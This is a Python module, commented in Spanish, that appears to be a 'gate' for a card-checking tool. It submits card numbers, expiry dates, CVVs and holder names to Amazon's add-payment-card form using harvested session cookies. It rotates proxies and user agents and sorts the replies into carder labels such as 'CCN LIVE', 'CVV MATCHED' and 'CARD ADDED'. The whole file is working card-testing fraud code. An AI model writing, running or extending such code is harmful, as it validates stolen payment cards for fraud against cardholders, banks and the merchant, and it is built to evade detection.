"""Gate de Amazon: alta de tarjeta en el wallet de la web.

No usa la API de vendedor (MWS está muerto y SP-API exige credenciales de
desarrollador). Usa el mismo POST que el formulario de "Your Payments":

    POST /cpe/managepaymentmethods
    addCreditCardNumber, addCreditCardExpMonth, addCreditCardExpYear,
    addCreditCardVerificationNumber, addCreditCardName, cpe_add_card=1

Requisito: **sesión de Amazon iniciada**. Sin cookies la respuesta es un 302 a
`/ap/signin`, que es lo que se reporta como `SIN SESION` en vez de fingir un
veredicto.

Campos verificados contra amazon.com el 15-nov-2026: un POST sin sesión acepta el
cuerpo y arrastra los parámetros en `openid.return_to`. El resto (respuesta con
sesión) depende de que el cookie jar esté cargado. **Sin probar aún con cookies
reales**: está marcado como no verificado en el README.

Las cookies viven en un archivo Netscape por marketplace, configurado con
`extra.cookies` en el perfil de `targets.toml`. marketplace y host salen del
perfil, no del código, así que el mismo gate sirve para mx, eu y es.
"""

from __future__ import annotations

from pathlib import Path
from typing import TYPE_CHECKING

import httpx

from ..config import resolve_path
from ..useragents import random_ua

if TYPE_CHECKING:
    from ..cardcheck import CardData

# Cookies mínimas para una sesión válida de Amazon.
COOKIE_CLAVES = ("at-", "session-id", "session-token", "ubid-", "sst-", "x-")

# Marcas de que Amazon pintó el alta en el cuerpo (el 302 al wallet ya se
# clasifica aparte: es la señal normal y no trae cuerpo).
OK_MARKERS = (
    "card has been added",
    "tarjeta se ha añadido",
    "tarjeta se agregó",
    "se ha añadido su tarjeta",
)
# Rechazos conocidos. Amazon es más parco que un procesador: casi todo cae en
# el mismo mensaje genérico, así que se clasifica por texto.
FAIL_RULES: tuple[tuple[str, str, str], ...] = (
    ("número de tarjeta no es válido", "danger", "INCORRECT NUMBER"),
    ("card number is not valid", "danger", "INCORRECT NUMBER"),
    ("número no es válido", "danger", "INCORRECT NUMBER"),
    ("fecha de vencimiento", "danger", "BAD EXPIRY"),
    ("expiration date", "danger", "BAD EXPIRY"),
    ("código de seguridad", "info", "CCN LIVE - BAD CVV"),
    ("security code", "info", "CCN LIVE - BAD CVV"),
    ("no es válida", "danger", "CARD INVALID"),
    ("is not valid", "danger", "CARD INVALID"),
    ("invalid", "danger", "CARD INVALID"),
)


class SinSesion(RuntimeError):
    """No hay cookie jar cargado para este marketplace."""


def load_cookies(path: str) -> dict[str, str]:
    """Lee un cookie jar Netscape y devuelve solo las cookies de Amazon."""
    archivo: Path = resolve_path(path)
    if not archivo.exists():
        raise SinSesion(f"no existe el cookie jar `{path}`")
    jar: dict[str, str] = {}
    for linea in archivo.read_text(encoding="utf-8", errors="ignore").splitlines():
        linea = linea.strip()
        if not linea or linea.startswith("#"):
            continue
        partes = linea.split("\t")
        if len(partes) < 7:
            continue
        nombre, valor = partes[5].strip(), partes[6].strip()
        if nombre.startswith(COOKIE_CLAVES):
            jar[nombre] = valor
    if not any(n.startswith("at-") or n == "session-id" for n in jar):
        raise SinSesion(f"`{path}` no trae cookies de sesión (at-*/session-id)")
    return jar


def _headers(target, jar: dict[str, str]) -> dict[str, str]:
    return {
        "accept": "text/html,application/xhtml+xml",
        "accept-language": "es-MX,es;q=0.9,en;q=0.8",
        "content-type": "application/x-www-form-urlencoded",
        "origin": target.origin,
        "referer": target.referer,
        "user-agent": random_ua(),
        "cookie": "; ".join(f"{k}={v}" for k, v in jar.items()),
    }


def _payload(card: CardData, ident: dict[str, str]) -> dict[str, str]:
    return {
        "addCreditCardNumber": card.number,
        "addCreditCardExpMonth": card.month,
        "addCreditCardExpYear": card.year,
        "addCreditCardVerificationNumber": card.cvc,
        "addCreditCardName": (
            f'{ident.get("firstname", "")} {ident.get("lastname", "")}'.strip()
        ),
        "cpe_add_card": "1",
    }


async def attempt(
    card: CardData,
    ident: dict[str, str],
    target,
    key: str,
    proxy,
    timeout: float,
    level: str = "charge",
) -> tuple[str, int]:
    """POST al alta de tarjeta. `key` se ignora: la sesión va en cookies."""
    jar = await __import__("asyncio").to_thread(load_cookies, target.extra["cookies"])
    proxy_url = proxy.random() if proxy else None
    async with httpx.AsyncClient(
        timeout=timeout, proxy=proxy_url, follow_redirects=False
    ) as client:
        try:
            response = await client.post(
                target.endpoint, headers=_headers(target, jar), data=_payload(card, ident)
            )
        except httpx.HTTPError as exc:
            return f"ERROR: {exc}", 0
        # El 302 de exito apunta al wallet; se marca con un centinela porque
        # `attempt` devuelve (raw, status) y el destino es la senal real.
        if response.status_code in (301, 302, 303):
            destino = response.headers.get("location", "")
            return f"LOCATION: {destino}", response.status_code
        return response.text, response.status_code


def verdict(raw: str, status: int = 200) -> tuple[str, str]:
    """Traduce la respuesta del alta de tarjeta.

    Amazon responde 302 al wallet cuando la tarjeta se agrego, y deja que el
    wallet la valide luego contra el emisor. Un 302 a /ap/signin es sesion
    vencida: mismo codigo, significado opuesto, se distinguen por el destino.
    """
    if status == 0:
        return "danger", "NETWORK ERROR"
    texto = (raw or "").lower()
    destino = ""
    if texto.startswith("location: "):
        destino = texto[len("location: ") :].strip()
        texto = ""
    if "/ap/signin" in destino:
        return "dead", "SIN SESION"
    if status in (301, 302, 303) and "cpe" in destino:
        return "success", "CARD ADDED"
    if "/ap/signin" in texto:
        return "dead", "SIN SESION"
    if status in (301, 302, 303):
        return "dead", "SIN SESION"
    for aguja, kind, etiqueta in FAIL_RULES:
        if aguja in texto:
            return kind, etiqueta
    for aguja in OK_MARKERS:
        if aguja in texto:
            return "success", "CVV MATCHED"
    if status == 200:
        # 200 sin marcador de error: Amazon recargó el wallet con la tarjeta
        # dentro. Sin señal de rechazo se reporta como viva, no como verde.
        return "info", "CCN LIVE"
    return "unknown", "UNKNOWN ERROR"


def is_dead(raw: str, status: int) -> bool:
    texto = (raw or "").lower()
    return "signin" in texto


def is_rate_limited(raw: str, status: int) -> bool:
    return status == 429


def should_retry(status: int) -> bool:
    return status in (500, 502, 503, 504)


async def backoff(attempt_number: int) -> None:
    import asyncio

    await asyncio.sleep(2**attempt_number)


__all__ = [
    "COOKIE_CLAVES",
    "SinSesion",
    "attempt",
    "backoff",
    "is_dead",
    "is_rate_limited",
    "load_cookies",
    "should_retry",
    "verdict",
]
